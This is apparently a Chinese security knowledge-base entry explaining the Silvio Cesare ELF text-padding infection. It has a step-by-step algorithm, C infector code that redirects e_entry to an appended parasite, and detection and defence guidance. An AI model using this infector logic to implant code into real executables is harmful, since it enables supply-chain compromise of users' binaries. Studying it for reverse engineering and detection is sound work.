---
id: code-analysis-reverse-linux-elf-text-padding-silvio-page-shift-parasite-infection
title: ELF TEXT 段 Silvio 填充感染：在 text 段尾插入寄生代码并补齐整页（PAGE_SIZE），e_entry 指向该处、text 的 p_filesz/p_memsz 只增寄生代码长度、e_shoff 与后续 phdr p_offset / shdr sh_offset 顺移 PAGE_SIZE，寄生代码跳回原入口
type: scenario
domain: code-analysis
path: code-analysis/reverse/linux
technique: elf-text-silvio-padding-page-shift-parasite-infection
tags:
- reverse
- linux
- elf
- virus
- infection
- parasite
- text-segment
- padding
- entry-point
- section-header
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-16'
verification:
  verified_by: V1315
  verified_at: '2026-12-16T00:14:28+08:00'
  notes: 已对照原文全篇核对（无图片）：六步算法与完整 C 源码（silvio_text_infect/insert_parasite；e_shoff+=PAGE_SIZE、e_entry=phdr[TEXT].p_vaddr+原 p_filesz、p_filesz/p_memsz+=parasite_len、后续 phdr p_offset+=PAGE_SIZE、sh_addr>parasite_vaddr 的 sh_offset+=PAGE_SIZE 与末节 sh_size+=parasite_len、JMP_PATCH_OFFSET=1 写 old_e_entry、lseek(PAGE_SIZE-psize) 补零、last_chunk=hsize-end_of_text，输出文件增大一页）逐条一致；PAGE_SIZE=4096*3 与 4096 整数倍说明、检测线索（入口不在 text 节首而落段尾）一致。dedup 仅自匹配，3 个 related（data 段感染、逆向 text 段感染、文件大小不变的 TEXT 代码洞+PT_NOTE）为同族不同算法/不变量，非同一条链；4 个 wikilink 目标经 kb show 确认存在；无比赛名，无 sources 字段，domain=code-analysis 与 path 第一段一致；无 CVE/版本，未 set-versions。
url: /docs/code-analysis/reverse/linux/code-analysis-reverse-linux-elf-text-padding-silvio-page-shift-parasite-infection/
draft: false
kb_aliases:
- Silvio 填充感染
- Silvio Cesare text padding infection
- ELF 文本段填充感染
- text 段尾寄生 填充整页
- e_shoff 加 PAGE_SIZE
- 入口点在 text 段尾部
---

## 一句话结论

经典 Silvio 填充感染：在 ELF 可执行文件第一个 PT_LOAD（`p_offset==0` 的 TEXT 段）尾部（文件偏移 `p_offset + 原 p_filesz`）插入寄生代码并补齐到 `PAGE_SIZE` 的整数倍；为保持其后内容映射不变，需 `ehdr->e_shoff += PAGE_SIZE`、`e_entry = phdr[TEXT].p_vaddr + 原 p_filesz`、TEXT 的 `p_filesz/p_memsz += 寄生代码长度`、插入点之后各 phdr `p_offset += PAGE_SIZE`、text 末尾节 `sh_size += 寄生代码长度`、其后各 shdr `sh_offset += PAGE_SIZE`；寄生代码末尾把原入口 patch 进去（`mov eax, imm32; jmp rax`）跳回 OEP，宿主正常执行。

## 原理

- **ELF 布局**：`Ehdr->e_shoff` 指节头表（文件底部，紧挨各节内容之后）；第一个 `PT_LOAD`（`p_offset==0`）是包含 ELF 头的 TEXT 段；`p_offset/p_vaddr/p_filesz/p_memsz` 描述段在文件/内存的范围；`e_entry` 为 execve 后首条指令地址。
- **填充的意义**：在 text 尾部插入寄生代码后，其后的剩余内容（后续段、节头表）整体后移 `PAGE_SIZE`（4096 的整数倍/原文宏 `PAGE_SIZE 4096*3`），保持页对齐/段内存布局不变；本方法会让文件增大一页（不同于代码洞方案）。
- **六步算法（原文）**：
  1. `ehdr->e_shoff += PAGE_SIZE`：节头表整体后移一页；
  2. 定位 TEXT 段：`old_e_entry = ehdr->e_entry`；`end_of_text = p_offset + 原 p_filesz`；`parasite_vaddr = p_vaddr + 原 p_filesz`；`ehdr->e_entry = parasite_vaddr`；`p_filesz += parasite_len; p_memsz += parasite_len`；
  3. 对 `p_offset > TEXT 原尾` 的后续 phdr：`p_offset += PAGE_SIZE`；
  4. 节头：`sh_addr > parasite_vaddr` 的 `sh_offset += PAGE_SIZE`；`sh_addr + sh_size == parasite_vaddr` 的 text 最后一个节 `sh_size += parasite_len`；
  5. 写文件：写原文件 `[0, end_of_text)` → 把 `parasite[jmp_code_offset=1]` 处 4 字节 patch 为 `old_e_entry` → 写寄生代码 → `lseek(PAGE_SIZE - parasite_len)` 以零补齐整页 → 写原文件 `[end_of_text, EOF)`（`last_chunk = hsize - end_of_text`）；输出文件为原文件大 `PAGE_SIZE`；
  6. 运行：内核按新 `e_entry` 先执行寄生虫（如 `\xb8 <old_e_entry> \xff\xe0` = `mov eax, imm32; jmp rax`），随后回到原入口继续正常逻辑。
- **原文实现细节**：`silvio_text_infect` 遍历 phdr 找 `p_type==PT_LOAD && p_offset==0`（`break`），对 shdr 用 `sh_addr` 与 `parasite_vaddr` 比较做偏移/大小调整；`insert_parasite` 中 `*(uint32_t *)&parasite[JMP_PATCH_OFFSET] = old_e_entry;`（`JMP_PATCH_OFFSET=1` 对应 `\xb8` 后的 imm32）。
- **检测线索**：正常程序入口通常在 text 段/ `.text` 节首部（_start），Silvio 感染的 `e_entry` 落在 text 段尾部（最后一个节末尾）；作者小结即『检测入口点在 text 位置，正常入口在 text 节首部，而 text 感染技术的入口点不在 text 段最后一个节头部』。

## 触发条件

- 能改写并重新分发/落盘 ELF 可执行文件（供应链、镜像、制品库、本地可写路径等），目标未做完整性/签名校验；
- 目标为 Linux ELF（原文 ELF64，32 位同理）；`PAGE_SIZE` 取页对齐（4096 整数倍）；
- 寄生代码长度不超过所选 `PAGE_SIZE`（否则按整页倍数）；
- 加载器按 program header 映射，文本段可执行。

## 利用步骤

1. 读取目标 ELF 到内存，解析 Ehdr/Phdr/Shdr。
2. `ehdr->e_shoff += PAGE_SIZE`。
3. 找到 `p_type==PT_LOAD && p_offset==0` 的 TEXT 段：保存 `old_e_entry`、`o_text_filesz`、`end_of_text = p_offset + o_text_filesz`、`parasite_vaddr = p_vaddr + o_text_filesz`；`ehdr->e_entry = parasite_vaddr`；`p_filesz += parasite_len; p_memsz += parasite_len`；后续 phdr（`p_offset > end_of_text`）`p_offset += PAGE_SIZE`。
4. 调整 shdr：`sh_addr > parasite_vaddr` → `sh_offset += PAGE_SIZE`；`sh_addr + sh_size == parasite_vaddr` → `sh_size += parasite_len`。
5. 写新文件：原 `[0, end_of_text)` → 寄生代码（patch `offset 1` 处 4 字节为 `old_e_entry`）→ 零填充到 `PAGE_SIZE` → 原 `[end_of_text, EOF)`。
6. 运行验证：先执行寄生代码输出标记，再跳回 OEP 跑宿主原逻辑；`readelf -h/-l/-S` 核对入口/偏移。

## PoC

```c
// ELF64 Silvio 填充感染核心（原文）
#define PAGE_SIZE 4096*3
#define JMP_PATCH_OFFSET 1
char parasite_shellcode[] = "\xb8\x00\x00\x00\x00\xff\xe0"; // mov eax, imm32; jmp rax

ehdr->e_shoff += PAGE_SIZE;
old_e_entry = ehdr->e_entry;
for (i = 0; i < ehdr->e_phnum; i++) {
    if (phdr[i].p_type == PT_LOAD) {
        if (phdr[i].p_offset == 0) {
            o_text_filesz = phdr[i].p_filesz;
            end_of_text = phdr[i].p_offset + phdr[i].p_filesz;
            parasite_vaddr = phdr[i].p_vaddr + o_text_filesz;
            ehdr->e_entry = parasite_vaddr;
            phdr[i].p_filesz += parasite_len;
            phdr[i].p_memsz += parasite_len;
            for (j = i + 1; j < ehdr->e_phnum; j++)
                if (phdr[j].p_offset > phdr[i].p_offset + o_text_filesz)
                    phdr[j].p_offset += PAGE_SIZE;
        }
        break;
    }
}
for (i = 0; i < ehdr->e_shnum; i++) {
    if (shdr[i].sh_addr > parasite_vaddr)
        shdr[i].sh_offset += PAGE_SIZE;
    else if (shdr[i].sh_addr + shdr[i].sh_size == parasite_vaddr)
        shdr[i].sh_size += parasite_len;
}
// insert_parasite: 写原[0,end_of_text); *(uint32_t*)&parasite[JMP_PATCH_OFFSET]=old_e_entry;
// write parasite; lseek(ofd, PAGE_SIZE - parasite_len, SEEK_CUR); write 原[end_of_text, EOF)
```

## 变体与关联

- 关联：[[code-analysis-reverse-linux-elf-data-segment-parasite-infection]]（DATA 段尾感染，`e_shoff += parasite_size` 非整页填充）、[[code-analysis-reverse-linux-elf-text-padding-parasite-file-size-invariant]]（TEXT 代码洞+PT_NOTE→PT_LOAD，文件大小不变）、[[code-analysis-reverse-linux-elf-pt-note-to-load-injection]]（PT_NOTE 转 PT_LOAD 追加段）、[[code-analysis-reverse-linux-elf-reverse-text-segment-parasite-infection]]（逆向 text 向低址扩一页）。
- 变体：寄生代码可换任意 shellcode（保存/恢复寄存器后回跳）；`PAGE_SIZE` 取任意页对齐整数倍（原文小结）；32/64 位同算法，字段宽度不同。
- 边界：loader 不做映射校验/完整性；PIE 或严格段校验、依赖文件大小/哈希的校验会暴露感染。

## 检测与防御

- 检测：`e_entry` 不在 `.text`/text 段首部而落在 text 段末尾（最后节尾）——正常入口在 text 节首；`readelf` 中 text `p_filesz` 超过原 `.text` 节大小或文件整体增大一页、`e_shoff`/后续 phdr 偏移整体顺移；程序入口不在符号 `_start` 处；ELF 文件哈希/大小与基线比对；可用只读挂载/完整性校验发现。
- 防御：代码签名/IMA/EVM 完整性校验；构建/分发链路审计与制品哈希；禁止向可写目录分发可执行文件；校验 ELF 入口与段/节一致性。
